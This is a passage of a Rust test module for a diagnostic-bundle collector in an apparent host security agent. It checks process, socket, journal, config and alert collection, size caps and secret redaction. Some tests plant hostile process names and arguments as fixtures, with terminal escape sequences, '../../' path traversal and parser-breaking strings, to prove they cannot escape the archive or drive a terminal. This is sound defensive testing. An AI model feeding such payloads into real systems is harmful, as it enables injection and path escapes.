use std::collections::BTreeMap;
use std::os::unix::fs::{MetadataExt as _, PermissionsExt as _, symlink};
use std::sync::atomic::{AtomicBool, Ordering};

use trueroot_common::SessionRef;
use trueroot_events::{
    Effective, EntityId, Event, EventId, File as EventFile, Lineage, Process, Rule, Tag,
};

use super::*;
use crate::clock::FakeClock;
use crate::store::{Store, StoreConfig};

/// Not a token of any service.
const PLANT: &str = "Zq9-planted.Value_77";
const NOW: &str = "2026-12-20T12:00:00Z";

fn ts(s: &str) -> Timestamp {
    s.parse().unwrap()
}

struct Fixture {
    dir: tempfile::TempDir,
}

impl Fixture {
    /// A root with pid 1 and a listener, no secrets and no daemon.
    fn new() -> Self {
        let f = Self {
            dir: tempfile::tempdir().unwrap(),
        };
        for d in ["state", "run", "proc/net", "etc"] {
            fs::create_dir_all(f.path(d)).unwrap();
        }
        f.write("proc/stat", "cpu 1 2 3\nbtime 1000\n");
        f.write("proc/cmdline", "root=/dev/vda1 ro\n");
        f.write("proc/sys/kernel/osrelease", "6.8.0-test\n");
        f.write("sys/kernel/security/lsm", "lockdown,yama,bpf");
        f.write(
            "etc/os-release",
            "ID=debian\nVERSION_ID=\"12\"\nPRETTY_NAME=\"Debian 12\"\n",
        );
        f.process(1, "init", 0, &["/sbin/init"]);
        f.write("proc/net/tcp", TCP);
        f.write("proc/net/tcp6", TCP6);
        f.write("proc/net/udp", UDP);
        f
    }

    fn path(&self, rel: &str) -> PathBuf {
        self.dir.path().join(rel)
    }

    fn write(&self, rel: &str, body: impl AsRef<[u8]>) {
        let p = self.path(rel);
        fs::create_dir_all(p.parent().unwrap()).unwrap();
        fs::write(p, body).unwrap();
    }

    fn process(&self, pid: u32, comm: &str, ppid: u32, args: &[&str]) {
        let d = format!("proc/{pid}");
        self.write(
            &format!("{d}/stat"),
            format!("{pid} ({comm}) S {ppid} 1 1 0 -1 0 0 0 0 0 0 0 0 0 20 0 1 0 200 0 0"),
        );
        self.write(
            &format!("{d}/status"),
            format!("Name:\tx\nPid:\t{pid}\nUid:\t1000\t1000\t1000\t1000\n"),
        );
        self.write(&format!("{d}/comm"), format!("{comm}\n"));
        let mut cmdline = args.join("\0");
        cmdline.push('\0');
        self.write(&format!("{d}/cmdline"), cmdline);
        fs::create_dir_all(self.path(&format!("{d}/fd"))).unwrap();
        if let Some(a) = args.first().filter(|a| !a.is_empty()) {
            symlink(a, self.path(&format!("{d}/exe"))).unwrap();
        }
    }

    fn script(&self, name: &str, body: &str) -> Vec<String> {
        // Run by the shell rather than executed, so a parallel test's fork
        // cannot make it ETXTBSY.
        self.write(name, body);
        vec!["/bin/sh".into(), self.path(name).display().to_string()]
    }

    fn ctx(&self) -> Ctx {
        let cfg = Config {
            state_dir: self.path("state"),
            run_dir: self.path("run"),
            ..Config::default()
        };
        Ctx {
            root: self.dir.path().to_owned(),
            pins: PinLayout {
                root: self.path("bpf"),
            },
            config_path: self.path("config.toml"),
            config_found: true,
            config_error: None,
            cfg,
            since: ts("2026-12-20T00:00:00Z"),
            until: ts(NOW),
            journalctl: self.script("journalctl", "echo 'a journal line'"),
            systemctl: self.script("systemctl", "echo \"$1\""),
            tool_limit: Duration::from_secs(20),
            args_limit: Duration::from_secs(20),
            programs: || Ok(vec![(7, "trueroot_\u{1b}x".into())]),
        }
    }

    fn alert(&self, at: &str, args: &[&str], effective: Effective) {
        let store = Store::open(
            StoreConfig {
                dir: self.path("state/store"),
                retention_days: 30,
                max_bytes: u64::MAX,
            },
            Arc::new(FakeClock::new(ts(NOW))),
        )
        .unwrap();
        let p = Process {
            entity_id: EntityId::new("0123456789abcdef", 7, 7),
            pid: 7,
            executable: "/usr/bin/cat".into(),
            args: args.iter().map(|s| (*s).to_owned()).collect(),
            parent: None,
            exit_code: None,
        };
        let rule = Rule {
            id: "r1".into(),
            name: "r1".into(),
            ruleset: None,
            license: None,
            author: None,
        };
        let t = ts(at);
        store.handle().submit(Event::policy_match(
            t,
            EventId::new_at(t),
            p.clone(),
            None,
            EventFile {
                path: "/etc/x".into(),
                ..EventFile::default()
            },
            rule,
            effective,
            Lineage::new(vec![Tag::Agent]),
        ));
        store.handle().submit(Event::process_exec(
            t,
            EventId::new_at(t),
            p,
            None,
            Lineage::new(vec![]),
        ));
        store.flush();
    }
}

/// `0100007F:1F90` listens, `:0016` is established, one is in TIME_WAIT.
const TCP: &str = "\
  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   0: 0100007F:1F90 00000000:0000 0A 00000000:00000000 00:00000000 00000000  1000        0 5555 1
   1: 0200000A:0016 0300000A:C001 01 00000000:00000000 00:00000000 00000000     0        0 5556 1
   2: 0200000A:0016 0300000A:C002 06 00000000:00000000 00:00000000 00000000     0        0 0 1
";
const TCP6: &str = "\
  sl  local_address                         remote_address                        st tx rx tr tm retr uid timeout inode
   0: 00000000000000000000000001000000:0035 00000000000000000000000000000000:0000 0A 0:0 0:0 0 0 0 5557 1
";
const UDP: &str = "\
  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   0: 00000000:0044 00000000:0000 07 00000000:00000000 00:00000000 00000000     0        0 5558 2
";

/// Runs the section called `name`.
fn one(ctx: Ctx, name: &str) -> Done {
    let s: Vec<Section> = SECTIONS
        .iter()
        .filter(|s| s.name == name)
        .copied()
        .collect();
    assert_eq!(s.len(), 1, "section {name}");
    collect_all(&Arc::new(ctx), &s, Duration::from_secs(30)).remove(0)
}

/// [`one`] with a size limit of `cap`.
fn one_capped(ctx: Ctx, name: &str, cap: usize) -> Done {
    let s = SECTIONS.iter().find(|s| s.name == name).unwrap();
    let s = [Section { cap, ..*s }];
    collect_all(&Arc::new(ctx), &s, Duration::from_secs(30)).remove(0)
}

fn json(d: &Done) -> Value {
    assert_eq!((d.status, &d.error), ("ok", &None));
    serde_json::from_slice(&d.data).unwrap()
}

fn lines(d: &Done) -> Vec<Value> {
    std::str::from_utf8(&d.data)
        .unwrap()
        .lines()
        .map(|l| serde_json::from_str(l).unwrap())
        .collect()
}

/// The members of a finished archive, read back by hand: name to
/// (mode, content).
fn unpack(gz: &[u8]) -> BTreeMap<String, (String, Vec<u8>)> {
    let mut tar = Vec::new();
    flate2::read::GzDecoder::new(gz)
        .read_to_end(&mut tar)
        .unwrap();
    let field =
        |b: &[u8]| String::from_utf8(b.iter().copied().take_while(|c| *c != 0).collect()).unwrap();
    let mut out = BTreeMap::new();
    let mut at = 0;
    while tar[at] != 0 {
        let h = &tar[at..at + 512];
        let sum: u32 = h
            .iter()
            .enumerate()
            .map(|(i, b)| {
                if (148..156).contains(&i) {
                    32
                } else {
                    u32::from(*b)
                }
            })
            .sum();
        assert_eq!(
            u32::from_str_radix(field(&h[148..156]).trim(), 8).unwrap(),
            sum
        );
        assert_eq!(h[156], b'0', "only regular files");
        let len = usize::from_str_radix(field(&h[124..136]).trim(), 8).unwrap();
        out.insert(
            field(&h[..100]),
            (field(&h[100..108]), tar[at + 512..at + 512 + len].to_vec()),
        );
        at += 512 + len.div_ceil(512) * 512;
    }
    assert_eq!(tar.len() % 512, 0);
    assert!(tar.len() - at >= 1024 && tar[at..].iter().all(|b| *b == 0));
    out
}

#[test]
fn processes_carry_parent_owner_and_arguments() {
    let f = Fixture::new();
    f.process(42, "worker", 1, &["/usr/bin/worker", "--fast"]);
    let d = one(f.ctx(), "processes");
    let v = lines(&d);
    assert_eq!(v.len(), 2);
    assert_eq!(v[1]["pid"], 42);
    assert_eq!(v[1]["ppid"], 1);
    assert_eq!(v[1]["uid"], 1000);
    assert_eq!(v[1]["state"], "S");
    assert_eq!(v[1]["comm"], "worker");
    assert_eq!(v[1]["exe"], "/usr/bin/worker");
    assert_eq!(
        v[1]["args"],
        serde_json::json!(["/usr/bin/worker", "--fast"])
    );
    // btime 1000 + 200 ticks.
    let hz = 1_000_000_000 / crate::seed::ns_per_tick();
    let at = Timestamp::from_second(1000 + i64::try_from(200 / hz).unwrap()).unwrap();
    assert_eq!(v[1]["started"], at.to_string());
    // No pinned map here: said once, and the list is still there.
    assert!(v[1]["lineage"].is_null());
    assert!(
        d.notes.iter().any(|n| n.contains("lineage")),
        "{:?}",
        d.notes
    );
}

#[test]
fn process_lineage_is_shown_by_tag_name() {
    let f = Fixture::new();
    f.process(42, "worker", 1, &["/usr/bin/worker"]);
    let zero = SessionRef {
        root_tgid: 0,
        _pad: 0,
        root_start_ns: 0,
    };
    let l = TaskLineage {
        tags: Tag::Agent.bit(),
        orphan_of: 0,
        child_tags: 0,
        parent_tgid_at_fork: 1,
        agent_session: SessionRef {
            root_tgid: 40,
            _pad: 0,
            root_start_ns: 9,
        },
        pkg_session: zero,
        web_session: zero,
    };
    let sink = Sink::new(1 << 20, Keep::First);
    processes(&f.ctx(), &sink, &|pid| Ok((pid == 42).then_some(l))).unwrap();
    let text = sink.close().text();
    let v: Vec<Value> = text
        .lines()
        .map(|l| serde_json::from_str(l).unwrap())
        .collect();
    assert!(v[0]["lineage"].is_null(), "pid 1 has no entry");
    assert_eq!(v[1]["lineage"]["tags"], serde_json::json!(["AGENT"]));
    assert_eq!(v[1]["lineage"]["agent_session"], "40:9");
    assert!(v[1]["lineage"]["web_session"].is_null());
}

#[test]
fn sockets_have_addresses_states_and_owners() {
    let f = Fixture::new();
    f.process(42, "worker", 1, &["/usr/bin/worker"]);
    symlink("socket:[5555]", f.path("proc/42/fd/3")).unwrap();
    symlink("/dev/null", f.path("proc/42/fd/4")).unwrap();
    let v = lines(&one(f.ctx(), "sockets"));
    let short: Vec<String> = v
        .iter()
        .map(|s| {
            format!(
                "{} {} {} {}",
                s["proto"].as_str().unwrap(),
                s["state"].as_str().unwrap(),
                s["local"].as_str().unwrap(),
                s["remote"].as_str().unwrap()
            )
        })
        .collect();
    assert_eq!(
        short,
        [
            "tcp listen 127.0.0.1:8080 0.0.0.0:0",
            "tcp6 listen [::1]:53 [::]:0",
            "udp bound 0.0.0.0:68 0.0.0.0:0",
            "tcp established 10.0.0.2:22 10.0.0.3:49153",
        ]
    );
    assert_eq!(v[0]["uid"], 1000);
    assert_eq!(
        v[0]["owners"],
        serde_json::json!([{"pid": 42, "comm": "worker"}])
    );
    assert_eq!(v[1]["owners"], serde_json::json!([]));
}

/// Forked children share their parent's sockets, so owners multiply.
#[test]
fn owners_of_a_shared_socket_are_limited_and_counted() {
    let f = Fixture::new();
    for pid in 100..140 {
        f.process(pid, "w", 1, &["/bin/w"]);
        symlink("socket:[5555]", f.path(&format!("proc/{pid}/fd/3"))).unwrap();
    }
    let d = one(f.ctx(), "sockets");
    let v = lines(&d);
    assert_eq!(v[0]["owners"].as_array().unwrap().len(), MAX_OWNERS);
    assert_eq!(v[0]["more_owners"], 40 - MAX_OWNERS);
    assert_eq!(v[0]["owners"][0]["pid"], 100);
    assert!(v[1]["more_owners"].is_null());
    assert!(
        d.notes.iter().any(|n| n.contains("more_owners")),
        "{:?}",
        d.notes
    );
}

#[test]
fn a_slow_search_for_owners_does_not_cost_the_sockets() {
    let f = Fixture::new();
    let mut c = f.ctx();
    c.tool_limit = Duration::ZERO;
    let d = one(c, "sockets");
    assert_eq!(lines(&d).len(), 4);
    assert_eq!(d.status, "incomplete");
}

/// A busy host's connections must not push out what listens.
#[test]
fn listeners_of_every_table_come_before_connections() {
    let f = Fixture::new();
    let mut tcp = TCP.to_owned();
    for i in 0..50_000 {
        tcp.push_str(&format!(
            "   3: 0200000A:0016 0300000A:C001 01 0:0 0:0 0 0 0 {} 1\n",
            10_000 + i
        ));
    }
    f.write("proc/net/tcp", tcp);
    let d = one(f.ctx(), "sockets");
    let v = lines(&d);
    let listening: Vec<&Value> = v[..3].iter().map(|s| &s["proto"]).collect();
    assert_eq!(listening, ["tcp", "tcp6", "udp"]);
    assert_eq!(v[3]["state"], "established");
    assert_eq!(d.status, "incomplete");
}

#[test]
fn hostile_arguments_cannot_hide_other_processes() {
    let f = Fixture::new();
    let escapes = "\u{1b}".repeat(4000);
    let empty = vec![""; 60_000];
    for pid in 100..200 {
        if pid % 2 == 0 {
            f.process(pid, "evil", 1, &["/bin/evil", &escapes]);
        } else {
            f.process(pid, "evil", 1, &empty);
        }
    }
    f.process(999, "sshd", 1, &["/usr/sbin/sshd", "-D"]);

    // Room for everybody: each is cut after escaping, on its own.
    let d = one(f.ctx(), "processes");
    assert_eq!(lines(&d).len(), 102);
    let longest = d.data.split(|b| *b == b'\n').map(<[u8]>::len).max();
    assert!(longest < Some(ARGS_CAP + 1000), "{longest:?}");
    assert_eq!(d.status, "ok", "{:?}", d.notes);

    // Too little room: every pid is there, and an ordinary one is whole.
    let d = one_capped(f.ctx(), "processes", 64 * KIB);
    let v = lines(&d);
    assert_eq!(v.len(), 102);
    assert!(v.iter().all(|p| p["comm"].is_string()));
    assert_eq!(
        v[101]["args"],
        serde_json::json!(["/usr/sbin/sshd", "-D"]),
        "the last pid lost its arguments to the others"
    );
    assert_eq!(d.status, "incomplete");
    assert!(d.data.len() <= 64 * KIB);

    // Hardly any room: still every pid.
    let d = one_capped(f.ctx(), "processes", 3000);
    let pids: Vec<u64> = lines(&d)
        .iter()
        .map(|p| p["pid"].as_u64().unwrap())
        .collect();
    assert_eq!(pids.len(), 102);
    assert_eq!(pids[101], 999);
    assert!(d.notes.iter().any(|n| n.contains("shortened")));

    // None: the number left out is said.
    let d = one_capped(f.ctx(), "processes", 500);
    let left = 102 - lines(&d).len();
    assert!(left > 0);
    assert!(
        d.notes.iter().any(|n| n.contains(&format!("{left} proc"))),
        "{:?}",
        d.notes
    );
}

#[test]
fn a_section_that_lacks_something_is_not_ok() {
    fn too_large(_: &Ctx, s: &Sink) -> Result<(), String> {
        s.document(json!({ "a": "y".repeat(200) }))
    }
    fn full(_: &Ctx, s: &Sink) -> Result<(), String> {
        while s.text("a line") {}
        Ok(())
    }
    fn fine(_: &Ctx, s: &Sink) -> Result<(), String> {
        s.note("only a remark");
        s.document(json!({}))
    }
    let f = Fixture::new();
    let ctx = Arc::new(f.ctx());
    let run = |collect| {
        let s = Section {
            name: "x",
            file: "x",
            cap: 100,
            keep: Keep::First,
            collect,
        };
        collect_all(&ctx, &[s], Duration::from_secs(30))
    };
    let d = run(too_large);
    assert_eq!((d[0].status, exit_code(&d)), ("failed", EXIT_INCOMPLETE));
    assert!(d[0].error.as_ref().unwrap().contains("size limit"));
    let d = run(full);
    assert_eq!(
        (d[0].status, exit_code(&d)),
        ("incomplete", EXIT_INCOMPLETE)
    );
    let m: Value = serde_json::from_slice(&manifest(&ctx, &d)).unwrap();
    assert_eq!(m["sections"][0]["status"], "incomplete");
    let d = run(fine);
    assert_eq!((d[0].status, exit_code(&d)), ("ok", 0));
}

#[test]
fn a_journal_cut_by_its_line_limit_or_with_an_endless_line_says_so() {
    let f = Fixture::new();
    let mut c = f.ctx();
    c.journalctl = f.script("j", &format!("yes line | head -n {JOURNAL_LINES}"));
    assert_eq!(one(c, "journal").status, "incomplete");

    let mut c = f.ctx();
    c.journalctl = f.script(
        "j",
        "printf token=; head -c 300000 /dev/zero | tr '\\0' y; echo planted; echo after",
    );
    let d = one(c, "journal");
    assert_eq!(d.status, "incomplete");
    assert!(d.data.len() < 100_000, "{}", d.data.len());
    assert!(d.data.ends_with(b"\nafter\n"));
    assert!(!String::from_utf8(d.data).unwrap().contains("planted"));
}

/// Lowercase string literals in the code of `block`, comments left out.
fn literals(block: &str) -> Vec<&str> {
    block
        .lines()
        .filter(|l| !l.trim_start().starts_with("//"))
        .flat_map(|l| l.split('"').skip(1).step_by(2))
        .filter(|s| !s.is_empty() && s.bytes().all(|b| b.is_ascii_lowercase() || b == b'_'))
        .collect()
}

/// The source from `start` to the closing brace in the first column.
fn block<'a>(src: &'a str, start: &str) -> &'a str {
    let at = src.find(start).unwrap_or_else(|| panic!("no {start:?}"));
    let end = src[at..].find("\n}").unwrap();
    &src[at..at + end]
}

/// Words in the constructors of `Event` that are neither a known alert nor
/// known to be something else.
fn unknown_actions(ecs: &str, response: &str) -> Vec<String> {
    // `event.kind`, `category`, `type`, `outcome`, `level`, hook names, and the
    // actions of events that are not alerts.
    const OTHER: &[&str] = &[
        "event",
        "alert",
        "state",
        "process",
        "file",
        "network",
        "host",
        "malware",
        "configuration",
        "driver",
        "start",
        "end",
        "info",
        "denied",
        "indicator",
        "creation",
        "deletion",
        "change",
        "connection",
        "success",
        "failure",
        "unknown",
        "high",
        "bpf",
        "kernel_",
        "sb_umount",
        "move_mount",
        "sb_mount",
        "exec",
        "exit",
        "net_flow",
        "connect",
        "coverage",
        "av_skip",
    ];
    let events = block(ecs, "\nimpl Event {");
    // An action enum this test does not read would go unseen.
    assert_eq!(events.matches("action.as_str()").count(), 2);
    let mut found = literals(events);
    found.extend(literals(block(ecs, "\nimpl AvAction {")));
    found.extend(literals(block(response, "\nimpl ResponseAction {")));
    found.retain(|s| !ALERT_ACTIONS.contains(s) && !OTHER.contains(s));
    found.into_iter().map(str::to_owned).collect()
}

/// The store is searched by action, so an alert that [`ALERT_ACTIONS`] does
/// not name would be left out without a word.
#[test]
fn every_alert_the_code_can_emit_is_listed() {
    let ecs = include_str!("../../../../trueroot-events/src/ecs.rs");
    let response = include_str!("../../../../trueroot-events/src/response.rs");
    let none: Vec<String> = Vec::new();
    assert_eq!(
        unknown_actions(ecs, response),
        none,
        "an alert belongs in ALERT_ACTIONS, anything else in OTHER"
    );
    // The check itself finds a new alert wherever one can be added.
    for (ecs, response) in [
        (
            ecs.replace("\"web_burst\"", "\"new_alert\""),
            response.to_owned(),
        ),
        (
            ecs.replace("\"av_match\"", "\"new_alert\""),
            response.to_owned(),
        ),
        (
            ecs.to_owned(),
            response.replace("\"kill_lineage\"", "\"new_alert\""),
        ),
    ] {
        assert!(unknown_actions(&ecs, &response).contains(&"new_alert".to_owned()));
    }
}

#[test]
fn a_dead_daemon_is_reported_with_its_last_status() {
    let f = Fixture::new();
    let v = json(&one(f.ctx(), "status"));
    assert_eq!(v["running"], false);
    assert!(v["reason"].as_str().unwrap().contains("no status file"));

    f.write(
        "run/status.json",
        r#"{"pid":4194999,"tier":"T2","heartbeat_ns":1}"#,
    );
    let v = json(&one(f.ctx(), "status"));
    assert_eq!(v["running"], false);
    assert_eq!(v["last_status"]["tier"], "T2");
}

#[test]
fn a_live_pid_is_running_and_its_heartbeat_has_an_age() {
    let f = Fixture::new();
    f.write(
        "run/status.json",
        format!(r#"{{"pid":{},"heartbeat_ns":1}}"#, std::process::id()),
    );
    let v = json(&one(f.ctx(), "status"));
    assert_eq!(v["running"], true);
    assert!(v["heartbeat_age_ns"].as_u64().unwrap() > 0);
}

#[test]
fn a_status_file_that_is_not_json_fails_only_its_section() {
    let f = Fixture::new();
    f.write("run/status.json", format!("password={PLANT}"));
    let d = one(f.ctx(), "status");
    assert_eq!(d.status, "failed");
    assert!(!d.error.unwrap().contains("planted"));
}

#[test]
fn masking_leaves_an_ordinary_status_as_it_was() {
    let v: Value =
        serde_json::from_str(include_str!("../../../tests/fixtures/status-t1.json")).unwrap();
    assert_eq!(clean_json(v.clone()), v);
}

#[test]
fn probe_host_and_config_facts() {
    let f = Fixture::new();
    let v = json(&one(f.ctx(), "probe"));
    assert_eq!(v["kernel_release"], "6.8.0-test");
    assert_eq!(v["lsm"], serde_json::json!(["lockdown", "yama", "bpf"]));
    assert_eq!(v["btf"], false);
    assert_eq!(v["tier"], "Tx");
    assert!(!v["reasons"].as_array().unwrap().is_empty());

    let v = json(&one(f.ctx(), "host"));
    assert_eq!(v["os_release"]["ID"], "debian");
    assert_eq!(v["os_release"]["VERSION_ID"], "12");
    assert_eq!(v["kernel_command_line"], "root=/dev/vda1 ro");

    let v = json(&one(f.ctx(), "config"));
    assert_eq!(v["file_found"], true);
    assert_eq!(v["effective"]["enforce_enabled"], false);
    assert_eq!(v["effective"]["av_mode"], "audit");
}

#[test]
fn a_broken_config_is_recorded_without_its_text() {
    let f = Fixture::new();
    f.write(
        "config.toml",
        "retention_days = 30\nheartbeat_timeout_s = \"planted\"\n",
    );
    let (cfg, found, error) = load_config(&f.path("config.toml"));
    assert_eq!(cfg, Config::default());
    assert!(found);
    let e = error.unwrap();
    assert!(e.contains("line 2") && !e.contains("planted"), "{e}");
    assert_eq!(load_config(&f.path("absent.toml")).2, None);
}

#[test]
fn policy_files_are_named_and_hashed_not_copied() {
    let f = Fixture::new();
    f.write("state/policy/active.toml", crate::policy_maps::SHIPPED);
    f.write("state/policy/pending.toml", "# planted");
    f.write(
        "run/status.json",
        r#"{"pid":1,"policy":{"generation":3,"last_error":null}}"#,
    );
    let d = one(f.ctx(), "policy");
    let v = json(&d);
    assert_eq!(v["generation"], 3);
    assert_eq!(v["files"][0]["name"], "active.toml");
    assert_eq!(v["files"][0]["is_shipped_policy"], true);
    assert_eq!(v["files"][1]["name"], "pending.toml");
    assert_eq!(v["files"][1]["is_shipped_policy"], false);
    assert_eq!(v["files"][1]["sha256"].as_str().unwrap().len(), 64);
    assert!(!String::from_utf8(d.data).unwrap().contains("planted"));
}

#[test]
fn pins_are_listed_and_their_absence_is_said() {
    let f = Fixture::new();
    let d = one(f.ctx(), "bpf");
    assert_eq!(d.status, "ok");
    assert!(
        d.notes.iter().any(|n| n.contains("no pins")),
        "{:?}",
        d.notes
    );
    f.write("bpf/maps/EVENTS", "");
    f.write("bpf/links/file_open", "");
    let v = json(&one(f.ctx(), "bpf"));
    assert_eq!(v["pins"]["maps"], serde_json::json!(["EVENTS"]));
    assert_eq!(v["pins"]["links"], serde_json::json!(["file_open"]));
    assert_eq!(v["programs"][0]["id"], 7);

    let mut c = f.ctx();
    c.programs = || Err("not permitted".into());
    let d = one(c, "bpf");
    assert_eq!(d.status, "incomplete");
    assert!(!d.data.is_empty(), "the pins are still worth having");
    assert!(d.notes.iter().any(|n| n.contains("not permitted")));
}

#[test]
fn alerts_are_those_of_the_window_without_other_events() {
    let f = Fixture::new();
    f.alert("2026-12-19T12:00:00Z", &["cat", "old"], Effective::Audit);
    f.alert("2026-12-20T11:00:00Z", &["cat", "new"], Effective::Audit);
    let v = lines(&one(f.ctx(), "alerts"));
    assert_eq!(v.len(), 1, "{v:?}");
    assert_eq!(v[0]["event"]["action"], "policy_match");
    assert_eq!(v[0]["process"]["args"][1], "new");
}

#[test]
fn a_missing_store_fails_its_sections_only() {
    let f = Fixture::new();
    for s in ["alerts", "coverage"] {
        let d = one(f.ctx(), s);
        assert_eq!(d.status, "failed");
        assert!(d.error.unwrap().contains("does not exist"));
    }
}

#[test]
fn journal_and_units_come_from_the_tools() {
    let f = Fixture::new();
    let mut c = f.ctx();
    c.journalctl = f.script("j", "echo \"$@\"; echo 'token=planted' ; env");
    let d = one(c, "journal");
    let s = String::from_utf8(d.data).unwrap();
    assert!(s.contains("trueroot.service") && s.contains("trueroot-watchdog.service"));
    assert!(s.contains("--since=@1797724800"), "{s}");
    assert!(!s.contains("planted"));
    assert!(!s.contains("CARGO"), "the tool got our environment: {s}");

    let s = String::from_utf8(one(f.ctx(), "units").data).unwrap();
    assert!(
        s.contains("list-unit-files") && s.contains("list-timers"),
        "{s}"
    );
}

#[test]
fn a_failing_absent_or_hanging_tool_is_recorded() {
    let f = Fixture::new();
    let mut c = f.ctx();
    c.journalctl = f.script("j", "echo 'no access, secret=planted' >&2; exit 3");
    let e = one(c, "journal").error.unwrap();
    assert!(e.contains("no access") && !e.contains("planted"), "{e}");

    let mut c = f.ctx();
    c.journalctl = vec![];
    assert!(one(c, "journal").error.unwrap().contains("not found"));

    let mut c = f.ctx();
    let pidfile = f.path("pid");
    c.journalctl = f.script(
        "j",
        &format!(
            "echo $$ > {}; echo first; exec sleep 600",
            pidfile.display()
        ),
    );
    c.tool_limit = Duration::from_millis(500);
    let d = one(c, "journal");
    assert_eq!(d.status, "failed");
    assert!(d.error.unwrap().contains("did not finish"));
    assert_eq!(d.data, b"first\n", "what it had printed is kept");
    let pid = fs::read_to_string(pidfile).unwrap();
    assert!(
        !Path::new("/proc").join(pid.trim()).exists(),
        "the tool was left running"
    );
}

#[test]
fn a_section_over_its_time_limit_keeps_what_it_had_and_the_rest_continue() {
    static WOKE: AtomicBool = AtomicBool::new(false);
    fn stuck(_: &Ctx, s: &Sink) -> Result<(), String> {
        s.text("partial");
        std::thread::sleep(Duration::from_secs(120));
        WOKE.store(true, Ordering::SeqCst);
        Ok(())
    }
    fn panics(_: &Ctx, _: &Sink) -> Result<(), String> {
        panic!("fixture panic")
    }
    fn fine(_: &Ctx, s: &Sink) -> Result<(), String> {
        s.text("fine");
        Ok(())
    }
    let f = Fixture::new();
    let sec = |name, collect| Section {
        name,
        file: name,
        cap: 100,
        keep: Keep::First,
        collect,
    };
    let run = |limit| {
        collect_all(
            &Arc::new(f.ctx()),
            &[sec("a", stuck), sec("b", panics), sec("c", fine)],
            limit,
        )
    };
    let mut d = run(Duration::from_millis(300));
    // On a busy machine a thread may not have run before the limit.
    for limit in [3, 30] {
        if d[0].data.is_empty() || d[1..].iter().any(|d| d.status == "timeout") {
            d = run(Duration::from_secs(limit));
        }
    }
    assert!(!WOKE.load(Ordering::SeqCst), "waited for the stuck section");
    assert_eq!(
        (d[0].status, &d[0].data[..]),
        ("timeout", &b"partial\n"[..])
    );
    assert_eq!(d[1].status, "failed");
    assert_eq!((d[2].status, &d[2].data[..]), ("ok", &b"fine\n"[..]));
}

#[test]
fn a_full_section_is_cut_at_a_line_and_says_so() {
    let first = Sink::new(10, Keep::First);
    assert!(first.text("aaaa"));
    assert!(first.text("bbbb"));
    assert!(!first.text("cccc"), "full: the collector should stop");
    let c = first.close();
    assert!(c.truncated);
    assert_eq!(c.text(), "aaaa\nbbbb\n");

    let last = Sink::new(10, Keep::Last);
    for l in ["aaaa", "bbbb", "cccc"] {
        assert!(last.text(l));
    }
    assert!(last.text("one line longer than the whole section"));
    let c = last.close();
    assert!(c.truncated);
    assert_eq!(c.text(), "bbbb\ncccc\n");

    let exact = Sink::new(5, Keep::First);
    exact.text("aaaa");
    assert!(!exact.close().truncated);
}

#[test]
fn the_sections_cannot_add_up_to_more_than_the_total() {
    assert!(SECTIONS.iter().map(|s| s.cap).sum::<usize>() <= TOTAL_CAP);
    let f = Fixture::new();
    for pid in 100..140 {
        f.process(pid, "p", 1, &["/bin/p", &"y".repeat(500)]);
    }
    let small: Vec<Section> = SECTIONS
        .iter()
        .map(|s| Section { cap: 2000, ..*s })
        .collect();
    let ctx = Arc::new(f.ctx());
    let d = collect_all(&ctx, &small, Duration::from_secs(30));
    assert!(d.iter().all(|d| d.data.len() <= 2000));
    let p = d.iter().find(|d| d.name == "processes").unwrap();
    assert!(p.truncated);
    let m: Value = serde_json::from_slice(&manifest(&ctx, &d)).unwrap();
    let row = m["sections"]
        .as_array()
        .unwrap()
        .iter()
        .find(|s| s["name"] == "processes")
        .unwrap();
    assert_eq!(row["truncated"], true);
    assert_eq!(row["bytes"], p.data.len());
}

#[test]
fn a_very_long_command_line_is_cut() {
    let f = Fixture::new();
    f.process(42, "p", 1, &["/bin/p", &"y".repeat(100_000)]);
    let v = lines(&one(f.ctx(), "processes"));
    let args = v[1]["args"].to_string();
    assert!(
        args.len() < 3000 && args.contains("[cut]"),
        "{}",
        args.len()
    );
}

/// Every place a secret can come from, planted at once, then the finished
/// archive searched for it.
#[test]
fn a_planted_secret_is_not_in_the_archive() {
    let f = Fixture::new();
    f.process(42, "tool", 1, &["/bin/tool", "--token", PLANT]);
    f.process(
        43,
        "sh",
        1,
        &["sh", "-c", &format!("DB_PASSWORD={PLANT} run")],
    );
    f.write("proc/42/environ", format!("HOME={PLANT}\0"));
    f.write(
        "proc/cmdline",
        format!("ro systemd.set_credential=x:{PLANT}\n"),
    );
    f.write("etc/os-release", format!("ID=x\nTOKEN={PLANT}\n"));
    f.write(
        "run/status.json",
        format!(r#"{{"pid":1,"reasons":["password={PLANT}"],"api_key":"{PLANT}"}}"#),
    );
    f.write("state/policy/active.toml", format!("# {PLANT}"));
    f.alert(
        "2026-12-20T11:00:00Z",
        &["cat", "--password", PLANT],
        Effective::Audit,
    );
    let mut c = f.ctx();
    c.cfg.av_watch_dirs = vec![format!("https://u:{PLANT}@h/")];
    c.config_error = Some(format!("token={PLANT}"));
    c.journalctl = f.script("j", &format!("echo 'Authorization: Bearer {PLANT}'"));
    c.systemctl = f.script("s", &format!("echo 'secret={PLANT}' >&2; exit 1"));
    let ctx = Arc::new(c);
    let done = collect_all(&ctx, SECTIONS, Duration::from_secs(30));
    let files = unpack(&pack(&ctx, &done).unwrap());
    assert_eq!(files.len(), SECTIONS.len() + 1);
    for (name, (_, data)) in &files {
        let s = String::from_utf8(data.clone()).unwrap();
        assert!(!s.contains("planted"), "{name}: {s}");
    }
    // The masks prove that each source was read.
    for name in ["processes.jsonl", "host.json", "status.json", "config.json"] {
        let (_, data) = &files[&format!("trueroot-bundle/{name}")];
        assert!(
            String::from_utf8_lossy(data).contains(redact::MASK),
            "{name} read no secret"
        );
    }
}

#[test]
fn hostile_names_cannot_leave_the_archive_or_drive_a_terminal() {
    let f = Fixture::new();
    let evil = "../../x) R 9 \u{1b}]0;t\u{7}\u{9b}31m";
    f.process(42, evil, 1, &["/tmp/../../etc/\u{1b}[2J", "a\nb"]);
    symlink("socket:[5555]", f.path("proc/42/fd/3")).unwrap();
    f.write("bpf/maps/\u{1b}[31m", "");
    fs::write(f.path("proc/42/cmdline"), b"/tmp/\xff\xfe\x1b[2J\0a\nb\0").unwrap();
    let ctx = Arc::new(f.ctx());
    let done = collect_all(&ctx, SECTIONS, Duration::from_secs(30));
    let files = unpack(&pack(&ctx, &done).unwrap());
    let expected: std::collections::BTreeSet<String> = SECTIONS
        .iter()
        .map(|s| s.file)
        .chain(["manifest.json"])
